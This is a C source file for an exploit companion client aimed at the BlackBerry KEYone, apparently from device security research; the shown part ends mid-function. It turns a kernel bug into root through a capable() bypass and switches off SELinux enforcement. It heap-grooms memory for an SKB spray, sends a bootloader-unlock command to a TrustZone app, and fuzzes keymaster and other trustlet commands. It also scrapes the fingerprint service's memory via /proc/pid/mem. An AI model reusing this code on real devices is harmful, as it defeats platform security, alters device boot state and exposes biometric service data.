#define _GNU_SOURCE
// qsee_client.c - root-window QSEECom unlock client for the BlackBerry KEYone.
//
// Started *before* the exploit as an ordinary shell process, it waits for the
// trigger's /data/local/tmp/root_go marker (written right after setuid(0)),
// then uses the global capable() bypass to setuid(0), disable SELinux, read the
// devinfo partition and send QSEECom command 0x203 to the "blackberry" TA.
// No exec() is needed after root, which sidesteps the EPERM on /data/local/tmp.
//
// Build (Android NDK r21e):
//   aarch64-linux-android27-clang -O2 -o qsee_client qsee_client.c \
//     -L<pull> -l:libQSEEComAPI.so -L<ndk-liblog> -llog \
//     -Wl,--allow-shlib-undefined -Wl,-rpath,/vendor/lib64
#include <dirent.h>
#include <dlfcn.h>
#include <errno.h>
#include <pthread.h>
#include <signal.h>
#include <sched.h>
#include <fcntl.h>
#include <poll.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

struct QSEECom_handle;
/* This device's libQSEEComAPI is the userspace-loading variant:
 * QSEECom_start_app(handle, path, app_name, size). */
extern int QSEECom_start_app(struct QSEECom_handle **handle, const char *path,
                             const char *app_name, uint32_t size);
extern int QSEECom_shutdown_app(struct QSEECom_handle **handle);
extern int QSEECom_send_cmd(struct QSEECom_handle *handle, void *send_buf,
                            uint32_t sbuf_len, void *rcv_buf, uint32_t rbuf_len);

#define DEV_SIZE 4096
#define UNLOCK_OFF 0x10
#define CRIT_OFF 0x18
#define DEFAULT_DEV "/dev/block/bootdevice/by-name/devinfo"
#define GO_PATH "/data/local/tmp/root_go"
#define TA_PATH "/firmware/image/blackberry.mdt"

static volatile sig_atomic_t cap_go;
static int g_load_only;
static int g_seq_unload;
static int g_tries = 4;
static int g_dmesg_after;
static int g_probe;
static int g_fuzz;
static int g_fpc;
static int g_fpc_inject;
static int g_fpc_enrol;
static int g_fpc_var;
static int g_fpc_mt;
static int g_fpc_end;
static int g_gx;
static int g_gx_fuzz;
static int g_gx2;
static int g_gx3;
static int g_gx4;
static int g_fpc_fuzzimg;
static int g_cpfw;
static int g_fpc_identify;
static int g_fpc_realgrab;
static int g_fpc_realgrab_loop;
static int g_fpc_seedimg;
static int g_fpc_oversize;
static int g_fpc_fsdb;
static int g_ta_enum;
static int g_ifaa;
static int g_ifaa_fuzz;
static int g_ifaa_tlv;
static int g_ifaa_crash;
static int g_ifaa_resp;
static int g_ifaa_in;
static int g_ifaa_wide;
static int g_ifaa_bound;
static int g_ifaa_bound2;
static int g_ifaa_crash2;
static int g_ifaa_bisect;
static int g_ifaa_teelog;
static int g_tzlog;
static int g_ifaa_cmp;
static int g_km_probe;
static int g_net_fd = -1;
static const char *g_seq;
static const char *g_go_path = "/data/local/tmp/root_go";
static volatile sig_atomic_t send_alarmed;
static void on_usr1(int s){ (void)s; cap_go = 1; }
static void on_alarm(int s){ (void)s; send_alarmed = 1; }

/* Anonymous memory hog: consume order-3+ buddy blocks so the GhostLock SKB
 * spray has to reclaim the freed slab page instead of fresh buddies. Pages
 * are refreshed periodically to resist zram/kswapd reclaim. */
static void *g_hog;
static size_t g_hog_sz;
static volatile int g_hog_run = 1;

static void hog_touch(void)
{
    if (!g_hog) return;
    for (size_t i = 0; i < g_hog_sz; i += 4096)
        *(volatile char *)((char *)g_hog + i) = 1;
}

static void *hog_thread(void *a)
{
    (void)a;
    while (g_hog_run) {
        hog_touch();
        usleep(100000);
    }
    return NULL;
}

static void start_hog(int mb)
{
    if (mb <= 0) return;
    size_t sz = (size_t)mb << 20;
    void *p = mmap(NULL, sz, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) {
        fprintf(stderr, "[*] hog mmap %d MB failed errno=%d\n", mb, errno);
        fflush(NULL); fsync(2);
        return;
    }
    g_hog = p; g_hog_sz = sz;
    hog_touch();
    pthread_t t;
    if (pthread_create(&t, NULL, hog_thread, NULL) != 0)
        fprintf(stderr, "[*] hog thread create failed\n");
    fprintf(stderr, "[*] hog %d MB at %p\n", mb, p);
    fflush(NULL); fsync(2);
}

/* Copy one file into o, but fork so a blocking debugfs read cannot hang us.
 * The TZ ring read sleeps in-kernel when the ring is empty. */
static void dump_file_timeout(FILE *o, const char *path, int timeout_ms)
{
    int p[2];
    fprintf(o, "\n#### %s\n", path);
    fflush(o);
    if (pipe(p) != 0) { fprintf(o, "pipe failed errno=%d\n", errno); return; }
    pid_t pid = fork();
    if (pid == 0) {
        close(p[0]);
        int fd = open(path, O_RDONLY | O_NONBLOCK);
        if (fd < 0) _exit(1);
        char b[4096];
        ssize_t n;
        while ((n = read(fd, b, sizeof(b))) > 0)
            (void)!write(p[1], b, n);
        _exit(0);
    }
    close(p[1]);
    struct pollfd pf = { .fd = p[0], .events = POLLIN };
    char b[4096];
    int waited = 0;
    long total = 0;
    while (waited < timeout_ms && total < 131072) {
        int r = poll(&pf, 1, 100);
        if (r > 0) {
            ssize_t n = read(p[0], b, sizeof(b));
            if (n > 0) { fwrite(b, 1, n, o); total += n; continue; }
            if (n == 0) break;
        }
        waited += 100;
        if (pid > 0) { int st; if (waitpid(pid, &st, WNOHANG) == pid) pid = -1; }
    }
    if (pid > 0) { kill(pid, SIGKILL); waitpid(pid, NULL, 0); }
    close(p[0]);
    fprintf(o, "[read %ld bytes]\n", total);
    fflush(o);
}

/* Root-only post-run diagnostics: TZ debug logs, buddyinfo, dmesg. */
static void dump_diag(void)
{
    char dpath[96];
    snprintf(dpath, sizeof(dpath), "/data/local/tmp/client_diag_%d.txt", getpid());
    FILE *o = fopen(dpath, "w");
    if (!o) return;
    setvbuf(o, NULL, _IONBF, 0);
    fprintf(o, "== diag uid=%d euid=%d\n", getuid(), geteuid());
    mkdir("/data/local/tmp/dbg", 0777);
    int mr = mount("none", "/data/local/tmp/dbg", "debugfs", 0, NULL);
    fprintf(o, "mount debugfs rc=%d errno=%d\n", mr, errno);
    dump_file_timeout(o, "/data/local/tmp/dbg/tzdbg/qsee_log", 1500);
    dump_file_timeout(o, "/data/local/tmp/dbg/tzdbg/log", 1500);
    dump_file_timeout(o, "/data/local/tmp/dbg/tzdbg/reset", 800);
    dump_file_timeout(o, "/proc/buddyinfo", 800);
    char *kb = malloc(65536);
    if (kb) {
        long n = syscall(SYS_syslog, 3, kb, 65536); /* SYSLOG_ACTION_READ_ALL */
        fprintf(o, "\n#### dmesg n=%ld\n", n);
        if (n > 0) fwrite(kb, 1, (size_t)n, o);
        free(kb);
    }
    fflush(o);
    fclose(o);
    chmod(dpath, 0644);
}

static uint64_t phys_of(void *p) {
    int fd = open("/proc/self/pagemap", O_RDONLY);
    if (fd < 0) return 0;
    uint64_t entry = 0;
    off_t off = ((uintptr_t)p / 4096) * 8;
    if (pread(fd, &entry, 8, off) != 8) { close(fd); return 0; }
    close(fd);
    if (!(entry & (1ULL << 63))) return 0;
    uint64_t pfn = entry & ((1ULL << 55) - 1);
    return pfn * 4096 + ((uintptr_t)p & 0xfff);
}

static void usage(const char *a) {
    fprintf(stderr, "usage: %s [--wait-go] [--all-modes] [--dev-block PATH] "
                    "[--dev FILE] [--ptr MODE] [--inline] [--cmd N] "
                    "[--name S] [--start-size N] [--critical]\n", a);
}

static int setenforce0(void) {
    int fd = open("/sys/fs/selinux/enforce", O_WRONLY);
    if (fd < 0) { fprintf(stderr, "[*] open enforce: %s\n", strerror(errno)); return -1; }
    ssize_t n = write(fd, "0", 1);
    int e = errno;
    close(fd);
    fprintf(stderr, "[*] setenforce 0 -> %zd errno=%d\n", n, e);
    return n == 1 ? 0 : -1;
}

static int load_dev_block(const char *path, void *dev) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) { fprintf(stderr, "[!] open %s: %s\n", path, strerror(errno)); return -1; }
    uint64_t sz = 0;
    if (ioctl(fd, 0x80081272 /* BLKGETSIZE64 */, &sz) < 0 || sz == 0)
        sz = lseek(fd, 0, SEEK_END);
    off_t start = 0;
    if (sz > DEV_SIZE) start = (off_t)(sz - DEV_SIZE);
    ssize_t n = pread(fd, dev, DEV_SIZE, start);
    close(fd);
    fprintf(stderr, "[*] devinfo block size=%llu start=%lld read=%zd\n",
            (unsigned long long)sz, (long long)start, n);
    return n == DEV_SIZE ? 0 : -1;
}

static int load_dev_file(const char *path, void *dev) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) { fprintf(stderr, "[!] open %s: %s\n", path, strerror(errno)); return -1; }
    struct stat st;
    ssize_t n = -1;
    if (fstat(fd, &st) == 0) {
        size_t want = st.st_size < DEV_SIZE ? st.st_size : DEV_SIZE;
        off_t start = st.st_size > DEV_SIZE ? st.st_size - DEV_SIZE : 0;
        n = pread(fd, dev, want, start);
        fprintf(stderr, "[*] %s size=%lld start=%lld read=%zd\n",
                path, (long long)st.st_size, (long long)start, n);
    }
    close(fd);
    return n > 0 ? 0 : -1;
}

static uint32_t parse_ptr(const char *mode, void *dev) {
    if (!strcmp(mode, "user")) return (uint32_t)(uintptr_t)dev;
    if (!strcmp(mode, "phys")) {
        uint64_t pa = phys_of(dev);
        fprintf(stderr, "[*] dev va=%p phys=%#llx\n", dev, (unsigned long long)pa);
        return (uint32_t)pa;
    }
    if (!strcmp(mode, "zero")) return 0;
    if (!strncmp(mode, "off:", 4)) return (uint32_t)strtoul(mode + 4, NULL, 0);
    return 0;
}

static const char *g_path = "/firmware/image";

static void kmsg_dump_loop(void) {
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return;
    int of = open("/data/local/tmp/kmsg.log", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (of < 0) return;
    for (;;) {
        char b[2048];
        ssize_t n = read(fd, b, sizeof(b));
        if (n > 0) { write(of, b, (size_t)n); fsync(of); }
        else usleep(20000);
    }
}

static int kmsg_started;
static void maybe_start_kmsg(void) {
    if (kmsg_started || getuid() != 0) return;
    kmsg_started = 1;
    pid_t p = fork();
    if (p == 0) { kmsg_dump_loop(); _exit(0); }
}

static int send_hdr(struct QSEECom_handle *h, uint32_t cmd, uint32_t ptr,
                    uint32_t hlen, const char *tag) {
    uint8_t sbuf[12];
    uint8_t *resp = calloc(1, 16384);
    if (!resp) return -1;
    memcpy(sbuf + 0, &cmd, 4);
    memcpy(sbuf + 4, &ptr, 4);
    memcpy(sbuf + 8, &hlen, 4);
    errno = 0;
    send_alarmed = 0;
    alarm(12);
    int r = QSEECom_send_cmd(h, sbuf, 12, resp, 16384);
    alarm(0);
    fprintf(stderr, "[*] %s cmd=%#x ptr=%#x len=%u -> %d errno=%d alarmed=%d\n",
            tag, cmd, ptr, hlen, r, errno, send_alarmed);
    for (int i = 0; i < 8; i++)
        fprintf(stderr, "    %s resp[%d]=%08x\n", tag, i, ((uint32_t *)resp)[i]);
    fflush(NULL); fsync(2);
    free(resp);
    return r;
}

static int g_km_write;
static int g_km_ion;
static int g_km_inline;
static int g_fprint;
static uint8_t *g_dev2buf;
static const char *g_dev2_path;
static int send_buf_raw(struct QSEECom_handle *h, void *sb, uint32_t sl,
                        const char *tag);

/* Build header at 0, 4096-byte gap, payload at 4096 (page aligned within the
 * send buffer) and send it. absolute=1 -> ptr = qp+4096, else ptr = 4096. */
static void pad_send(struct QSEECom_handle *h, uint8_t *sb, uint32_t qp,
                     const void *pl, const char *tag, int absolute) {
    uint32_t cm = 0x203, ptr = absolute ? (qp + DEV_SIZE) : DEV_SIZE, len = DEV_SIZE;
    memset(sb, 0, 2 * DEV_SIZE);
    memcpy(sb + 0, &cm, 4);
    memcpy(sb + 4, &ptr, 4);
    memcpy(sb + 8, &len, 4);
    memcpy(sb + DEV_SIZE, pl, DEV_SIZE);
    send_buf_raw(h, sb, 2 * DEV_SIZE, tag);
}

/* Send an arbitrary shared-buffer image (header + inline payload). */
static int send_buf_raw(struct QSEECom_handle *h, void *sb, uint32_t sl,
                        const char *tag) {
    uint8_t *resp = calloc(1, 16384);
    if (!resp) return -1;
    errno = 0;
    send_alarmed = 0;
    alarm(12);
    int r = QSEECom_send_cmd(h, sb, sl, resp, 16384);
    alarm(0);
    fprintf(stderr, "[*] %s slen=%u -> %d errno=%d alarmed=%d\n",
            tag, sl, r, errno, send_alarmed);
    for (int i = 0; i < 8; i++)
        fprintf(stderr, "    %s resp[%d]=%08x\n", tag, i, ((uint32_t *)resp)[i]);
    fflush(NULL); fsync(2);
    free(resp);
    return r;
}

static uint64_t phys_dbg(void *p, const char *tag) {
    int fd = open("/proc/self/pagemap", O_RDONLY);
    uint64_t e = 0;
    ssize_t n = -1;
    int er = 0;
    if (fd >= 0) {
        off_t off = ((uintptr_t)p / 4096) * 8;
        n = pread(fd, &e, 8, off);
        er = errno;
        close(fd);
    } else {
        er = errno;
    }
    fprintf(stderr, "[*] phys_dbg %s p=%p fd=%d n=%zd errno=%d entry=%#llx\n",
            tag, p, fd, n, er, (unsigned long long)e);
    fflush(NULL); fsync(2);
    if (n == 8 && (e & (1ULL << 63)))
        return (e & ((1ULL << 55) - 1)) * 4096 + ((uintptr_t)p & 0xfff);
    return 0;
}

/* qsecom physical map: snapshot before start_app, diff after it, to identify
 * the buffer the driver allocates for this client's shared memory. */
struct ion_ent { uint32_t addr, size; };
static struct ion_ent g_ion_before[256];
static int g_ion_before_n;
static int g_dbg_ready;

static int ion_map_entries(struct ion_ent *out, int max) {
    if (!g_dbg_ready) {
        mkdir("/data/local/tmp/dbg", 0777);
        int mr = mount("none", "/data/local/tmp/dbg", "debugfs", 0, NULL);
        int me = errno;
        fprintf(stderr, "[*] mount debugfs -> %d errno=%d\n", mr, me);
        g_dbg_ready = 1;
    }
    const char *paths[2] = { "/data/local/tmp/dbg/ion/heaps/qsecom",
                             "/sys/kernel/debug/ion/heaps/qsecom" };
    FILE *f = NULL;
    for (int i = 0; i < 2 && !f; i++) f = fopen(paths[i], "r");
    if (!f) { fprintf(stderr, "[*] qsecom map open failed\n"); fflush(NULL); fsync(2); return -1; }
    char line[512];
    int in_map = 0, n = 0;
    while (fgets(line, sizeof(line), f)) {
        if (strstr(line, "Memory Map")) { in_map = 1; continue; }
        if (!in_map) continue;
        char *p = strstr(line, "0x0x");
        char *q = strstr(line, "(0x");
        if (!p || !q) continue;
        if (n < max) {
            out[n].addr = (uint32_t)strtoul(p + 2, NULL, 16);
            out[n].size = (uint32_t)strtoul(q + 3, NULL, 16);
            n++;
        }
    }
    fclose(f);
    return n;
}

static void ion_snapshot(void) {
    int n = ion_map_entries(g_ion_before, 256);
    g_ion_before_n = n < 0 ? 0 : n;
    fprintf(stderr, "[*] ion snapshot n=%d\n", g_ion_before_n);
    fflush(NULL); fsync(2);
}

static uint32_t ion_new_addr(uint32_t min_size) {
    struct ion_ent now[256];
    int n = ion_map_entries(now, 256);
    uint32_t best = 0, best_size = 0;
    for (int i = 0; i < n; i++) {
        if (now[i].size < min_size) continue;
        int seen = 0;
        for (int j = 0; j < g_ion_before_n; j++)
            if (g_ion_before[j].addr == now[i].addr) { seen = 1; break; }
        if (!seen) {
            fprintf(stderr, "[*] new ion buf addr=%#x size=%#x\n",
                    now[i].addr, now[i].size);
            if (now[i].size > best_size) { best = now[i].addr; best_size = now[i].size; }
        }
    }
    fflush(NULL); fsync(2);
    return best;
}

/* Place the payload inside the handle's ION shared buffer (which the driver
 * cache-cleans before the SCM call) and pass its physical address. */
static int send_payload_ion(struct QSEECom_handle *h, void *dev, uint32_t cmd,
                            uint32_t hlen, const char *tag) {
    uint8_t *ion = *(uint8_t **)h;
    uint32_t sblen = *(uint32_t *)((uint8_t *)h + 8);
    fprintf(stderr, "[*] %s ion=%p sb_len=%u\n", tag, (void *)ion, sblen);
    if (!ion || (uintptr_t)ion < 0x10000 || sblen < 8192) {
        fprintf(stderr, "[*] %s io\n", tag);
        return -1;
    }
    memcpy(ion + 4096, dev, DEV_SIZE);
    uint64_t pa = phys_of(ion + 4096);
    fprintf(stderr, "[*] %s payload@ion+4096 phys=%#llx\n", tag,
            (unsigned long long)pa);
    fflush(NULL); fsync(2);
    return send_hdr(h, cmd, (uint32_t)pa, hlen, tag);
}

/* Capture the kernel log right after a load attempt, before the BIDE/RPMB
 * spam scrolls the qseecom driver's error line away. */
static void dump_dmesg_tag(const char *tag, int rc)
{
    char path[96];
    snprintf(path, sizeof(path), "/data/local/tmp/dmesg_%d.txt", getpid());
    int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    char *b = malloc(65536);
    if (!b) { if (fd >= 0) close(fd); return; }
    long n = syscall(SYS_syslog, 3, b, 65536);
    if (fd >= 0 && n > 0) {
        dprintf(fd, "#### tag=%s rc=%d n=%ld\n", tag, rc, n);
        (void)!write(fd, b, (size_t)n);
        close(fd);
    }
    free(b);
}

/* Runtime command-ID sweep for the survey's exercise tables. Sends a
 * zeroed request whose first word is the command id; records return, errno
 * and the first response words. No shutdown of pre-loaded TAs. */
static void probe_sweep(void)
{
    static const char *apps[] = { "keymaster", "blackberry", "blackber" };
    char path[96];
    snprintf(path, sizeof(path), "/data/local/tmp/probe_%d.txt", getpid());
    FILE *o = fopen(path, "w");
    if (!o) return;
    setvbuf(o, NULL, _IONBF, 0);
    fprintf(o, "== probe uid=%d pid=%d\n", getuid(), getpid());
    uint32_t ranges[][2] = {
        {0x0, 0x20}, {0x100, 0x120}, {0x200, 0x210},
        {0x460, 0x470}, {0x7d0, 0x7d8},
        {0x1000, 0x1010}, {0x10000, 0x10010},
    };
    for (size_t a = 0; a < sizeof(apps) / sizeof(apps[0]); a++) {
        struct QSEECom_handle *h = NULL;
        int sr = QSEECom_start_app(&h, g_path, apps[a], 65536);
        fprintf(o, "## app=%s start rc=%d h=%p errno=%d\n", apps[a], sr, (void *)h, errno);
        fflush(o);
        if (sr != 0 || !h) continue;
        uint8_t *sb = calloc(1, 4096), *rb = calloc(1, 16384);
        if (!sb || !rb) { free(sb); free(rb); break; }
        for (size_t r = 0; r < sizeof(ranges) / sizeof(ranges[0]); r++) {
            for (uint32_t cmd = ranges[r][0]; cmd <= ranges[r][1]; cmd++) {
                /* Destructive persistent-storage writes and RAM policy writes
                 * are excluded from sweeps: 0x10d DELETE_KEY, 0x10e
                 * DELETE_ALL_KEYS (zeroes the keymaster partition), 0x207
                 * SET_VERSION. */
                if (cmd == 0x10d || cmd == 0x10e || cmd == 0x207) continue;
                memset(sb, 0, 4096);
                memset(rb, 0, 16384);
                *(uint32_t *)sb = cmd;
                errno = 0; send_alarmed = 0;
                alarm(8);
                int rc = QSEECom_send_cmd(h, sb, 16, rb, 16384);
                alarm(0);
                uint32_t *w = (uint32_t *)rb;
                fprintf(o, "cmd=%#06x rc=%d errno=%d%s resp=%08x %08x %08x %08x %08x %08x\n",
                        cmd, rc, errno, send_alarmed ? " ALARM" : "",
                        w[0], w[1], w[2], w[3], w[4], w[5]);
                fflush(o); fsync(2);
            }
        }
        free(sb); free(rb);
    }
    fclose(o);
    chmod(path, 0644);
    fprintf(stderr, "[*] probe sweep written to %s\n", path);
    fflush(NULL); fsync(2);
}

/* Inline-structure fuzz of keymaster's non-destructive legacy parsers.
 * Request = {cmd, fields...} sent inline; layout per notes/keymaster-legacy.md.
 * Destructive/gated IDs (0x10d, 0x10e, 0x201-0x203, 0x206, 0x207) are excluded. */
static uint64_t xs64(uint64_t *st)
{
    uint64_t x = *st ? *st : 0x9e3779b97f4a7c15ULL;
    x ^= x << 13; x ^= x >> 7; x ^= x << 17; *st = x; return x;
}

static void put32(uint8_t *b, uint32_t off, uint32_t v) { memcpy(b + off, &v, 4); }

/* Build a minimally plausible request; returns its base length. */
static uint32_t fuzz_build(uint32_t cmd, uint8_t *b)
{
    memset(b, 0, 0x400);
    put32(b, 0, cmd);
    switch (cmd) {
    case 0x101:
        return 4;
    case 0x102: case 0x103: case 0x104:
        put32(b, 4, 1); put32(b, 8, 1);
        return 0xc;
    case 0x105: case 0x106:
        put32(b, 4, 1);
        return 8;
    case 0x108: {
        /* valid AES-128 CBC/PKCS7 generate with six params from 0x0c */
        uint32_t p = 0x0c;
        put32(b, 4, 0x0c); put32(b, 8, 6);
        put32(b, p, 0x20000001); put32(b, p + 4, 0); put32(b, p + 8, 0); p += 12; /* PURPOSE ENCRYPT */
        put32(b, p, 0x20000001); put32(b, p + 4, 1); put32(b, p + 8, 0); p += 12; /* PURPOSE DECRYPT */
        put32(b, p, 0x10000002); put32(b, p + 4, 0x20); put32(b, p + 8, 0); p += 12; /* ALGORITHM AES */
        put32(b, p, 0x30000003); put32(b, p + 4, 0x80); put32(b, p + 8, 0); p += 12; /* KEY_SIZE 128 */
        put32(b, p, 0x20000004); put32(b, p + 4, 2); put32(b, p + 8, 0); p += 12; /* BLOCK_MODE CBC */
        put32(b, p, 0x20000006); put32(b, p + 4, 0x40); put32(b, p + 8, 0); p += 12; /* PADDING PKCS7 */
        return p; /* 0x54 */
    }
    case 0x109:
        put32(b, 4, 0x10); put32(b, 8, 0x10);
        put32(b, 0x0c, 1); put32(b, 0x10, 1);
        return 0x1c;
    case 0x10b: {
        /* AES-128 raw import: W=3, six params (same set as GENERATE),
         * K=0x18, M=16 raw key bytes, key material at 0x18. */
        uint32_t L = 0x28, p = L;
        put32(b, 4, 3);          /* W = 3 (raw format) */
        put32(b, 8, L);
        put32(b, 0xc, 6);
        put32(b, 0x10, 0x18);    /* K */
        put32(b, 0x14, 0x10);    /* M = 16 */
        memset(b + 0x18, 0, 0x10);
        put32(b, p, 0x20000001); put32(b, p + 4, 0); put32(b, p + 8, 0); p += 12;
        put32(b, p, 0x20000001); put32(b, p + 4, 1); put32(b, p + 8, 0); p += 12;
        put32(b, p, 0x10000002); put32(b, p + 4, 0x20); put32(b, p + 8, 0); p += 12;
        put32(b, p, 0x30000003); put32(b, p + 4, 0x80); put32(b, p + 8, 0); p += 12;
        put32(b, p, 0x20000004); put32(b, p + 4, 2); put32(b, p + 8, 0); p += 12;
        put32(b, p, 0x20000006); put32(b, p + 4, 0x40); put32(b, p + 8, 0); p += 12;
        return p; /* 0x70 */
    }
    case 0x10c:
        put32(b, 8, 0x644);
        return 0x20;
    case 0x10f:
        put32(b, 8, 1); put32(b, 0xc, 1);
        return 0x18;
    case 0x111: case 0x112:
        put32(b, 4, 0x1234); put32(b, 8, 0x5678); put32(b, 0xc, 0x10);
        return 0x1c;
    case 0x113:
        put32(b, 4, 0x1234); put32(b, 8, 0x5678);
        return 0xc;
    case 0x1001: case 0x1002:
        put32(b, 0x10, 1); put32(b, 0x14, 1); put32(b, 0x18, 1); put32(b, 0x1c, 1);
        return 0x20;
    case 0x1003:
        put32(b, 4, 1);
        return 8;
    case 0x1004:
        return 4;
    /* Legacy dispatcher ranges (handler 0x1745c for 1..4, 0x19628 for
     * 0x10001..0x10005): bare cmd word + zero header; mutations vary it. */
    case 0x1: case 0x2: case 0x3: case 0x4:
    case 0x10001: case 0x10002: case 0x10003: case 0x10004: case 0x10005:
        return 0x20;
    default:
        return 0;
    }
}

/* Return 1 if keymaster still answers GET_VERSION plausibly. */
static int km_alive(struct QSEECom_handle *h)
{
    uint8_t sb[12] = {0}, rb[64] = {0};
    put32(sb, 0, 0x200);
    errno = 0; send_alarmed = 0; alarm(3);
    int rc = QSEECom_send_cmd(h, sb, 12, rb, sizeof(rb));
    alarm(0);
    uint32_t w0 = 0; memcpy(&w0, rb, 4);
    return rc == 0 && w0 == 0;
}

static void net_open(void)
{
    const char *e = getenv("FUZZ_TCP");
    if (!e) return;
    char ip[64]; int port = 0;
    if (sscanf(e, "%63[^:]:%d", ip, &port) != 2 || port <= 0) return;
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return;
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = htons((uint16_t)port);
    if (inet_pton(AF_INET, ip, &sa.sin_addr) != 1 ||
        connect(fd, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
        close(fd);
        return;
    }
    g_net_fd = fd;
}

static void net_line(const char *l)
{
    if (g_net_fd >= 0) (void)!write(g_net_fd, l, strlen(l));
}

static uint8_t g_fuzz_rb[4096];
static uint32_t g_fuzz_status;
static uint8_t g_appblob[0x400];
static uint32_t g_appblob_len;
static uint8_t g_appfile[0x1000];
static uint32_t g_appfile_len;
static uint8_t g_req[0x1000];
static uint32_t g_req_len;

static int find_pid_contains(const char *needle)
{
    DIR *d = opendir("/proc");
    if (!d) return 0;
    int pid = 0;
    struct dirent *de;
    while ((de = readdir(d))) {
        if (de->d_name[0] < '0' || de->d_name[0] > '9') continue;
        char p[64];
        snprintf(p, sizeof(p), "/proc/%s/cmdline", de->d_name);
        int fd = open(p, O_RDONLY);
        if (fd < 0) continue;
        char b[256];
        ssize_t n = read(fd, b, sizeof(b) - 1);
        close(fd);
        if (n <= 0) continue;
        b[n] = 0;
        if (strstr(b, needle)) { pid = atoi(de->d_name); break; }
    }
    closedir(d);
    return pid;
}

static int find_keymaster_pid(void) { return find_pid_contains("keymaster"); }

/* Dump small rw mappings (the FPC HAL's registered shared buffer, ~1152 B)
 * from the fingerprint service process; the HAL's last init command/response
 * pair is still there. */
static int fpc_cmdish(uint32_t w)
{
    switch (w) {
    case 0x00: case 0x03: case 0x04: case 0x05: case 0x07: case 0x08:
    case 0x09: case 0x0A: case 0x0B: case 0x0C: case 0x0F: case 0x10:
    case 0x11: case 0x12: case 0x13: case 0x14: case 0x15: case 0x17:
    case 0x19: case 0x1A: case 0x1F: case 0x20: case 0x21: case 0x22:
    case 0x23: case 0x24: case 0x25: case 0x2A: case 0x2B: case 0x2C:
        return 1;
    default:
        return 0;
    }
}

static void scan_fp_shared(void)
{
    int pid = find_pid_contains("fingerprint");
    if (pid <= 0) return;
    char mpath[64], mempath[64];
    snprintf(mpath, sizeof(mpath), "/proc/%d/maps", pid);
    snprintf(mempath, sizeof(mempath), "/proc/%d/mem", pid);
    FILE *mf = fopen(mpath, "r");
    if (!mf) return;
    int mfd = open(mempath, O_RDONLY);
    if (mfd < 0) { fclose(mf); return; }
    FILE *out = fopen("/data/local/tmp/kmreq.log", "a");
    if (out) { fprintf(out, "FPSCAN pid=%d\n", pid); fflush(out); fsync(fileno(out)); }
    char line[256];
    int hits = 0;
    uint8_t *buf = malloc(0x100000);
    /* Targeted hunt: the HAL's QSEECom handle is a 16-byte struct
     * {void *buf; uint32_t len; int fd;} with len ~0x80/0x100/1024..1152.
     * Read the buffer it points at and dump it if it looks like an FPC
     * command/response (either wire order). */
    if (buf) {
        int fhits = 0;
        FILE *mh = fopen(mpath, "r");
        char hl[256];
        while (mh && fgets(hl, sizeof(hl), mh) && fhits < 4) {
            unsigned long a = 0, b = 0;
            char ps[8] = {0};
            if (sscanf(hl, "%lx-%lx %7s", &a, &b, ps) != 3) continue;
            if (ps[0] != 'r' || ps[1] != 'w') continue;
            unsigned long sz = b - a;
            if (sz < 0x10 || sz > 0x2000000UL) continue;
            for (unsigned long off = a; off + 0x10 <= b && fhits < 4; ) {
                size_t want = (b - off > 0x100000) ? 0x100000 : (size_t)(b - off);
                ssize_t n = pread(mfd, buf, want, (off_t)off);
                if (n <= 0) break;
                for (ssize_t i = 0; i + 0x10 <= n && fhits < 4; i += 8) {
                    uint64_t ptr; uint32_t ln, fd;
                    memcpy(&ptr, buf + i, 8);
                    memcpy(&ln, buf + i + 8, 4);
                    memcpy(&fd, buf + i + 12, 4);
                    if (ptr < 0x10000000ULL || ptr > 0x7fffffffffffULL) continue;
                    if (ln < 0x40 || ln > 0x800) continue;
                    if (fd < 3 || fd > 1024) continue;
                    uint8_t hb[192];
                    ssize_t hn = pread(mfd, hb, sizeof(hb), (off_t)ptr);
                    if (hn < 128) continue;
                    uint32_t w0, w1;
                    memcpy(&w0, hb, 4); memcpy(&w1, hb + 4, 4);
                    int ok = (fpc_cmdish(w0) && w0 != 0) ||
                             (fpc_cmdish(w1) && w1 != 0 && w0 <= 0x1000);
                    if (!ok) continue;
                    fhits++;
                    if (out) {
                        fprintf(out, "FHANDLE struct=%lx ptr=%llx len=%#x fd=%d w=%08x %08x\n",
                                off + (unsigned long)i, (unsigned long long)ptr, ln, (int)fd, w0, w1);
                        for (int k = 0; k < 192; k += 16) {
                            fprintf(out, "%04x:", k);
                            for (int j = 0; j < 16; j++) fprintf(out, " %02x", hb[k + j]);
                            fprintf(out, "\n");
                        }
                        fflush(out); fsync(fileno(out));
                    }
                }
                off += n;
            }
        }
        if (mh) fclose(mh);
    }
    if (!buf) { close(mfd); fclose(mf); if (out) fclose(out); return; }
    while (fgets(line, sizeof(line), mf) && hits < 6) {
        unsigned long a = 0, b = 0;
        char perms[8] = {0};
        if (sscanf(line, "%lx-%lx %7s", &a, &b, perms) != 3) continue;
        if (perms[0] != 'r' || perms[1] != 'w') continue;
        unsigned long sz = b - a;
        if (sz < 0x400 || sz > 0x2000000UL) continue;
        for (unsigned long off = a; off < b && hits < 6; ) {
            size_t want = (b - off > 0x100000) ? 0x100000 : (size_t)(b - off);
            ssize_t n = pread(mfd, buf, want, (off_t)off);
            if (n <= 0) break;
            for (ssize_t i2 = 0; i2 + 192 <= n && hits < 6; i2 += 4) {
                uint32_t w0, w1, r0, r1, r2, r3;
                memcpy(&w0, buf + i2, 4); memcpy(&w1, buf + i2 + 4, 4);
                if (w0 == 0 || !fpc_cmdish(w0) || w1 > 0x1000) continue;
                memcpy(&r0, buf + i2 + 0x40, 4); memcpy(&r1, buf + i2 + 0x44, 4);
                memcpy(&r2, buf + i2 + 0x48, 4); memcpy(&r3, buf + i2 + 0x4c, 4);
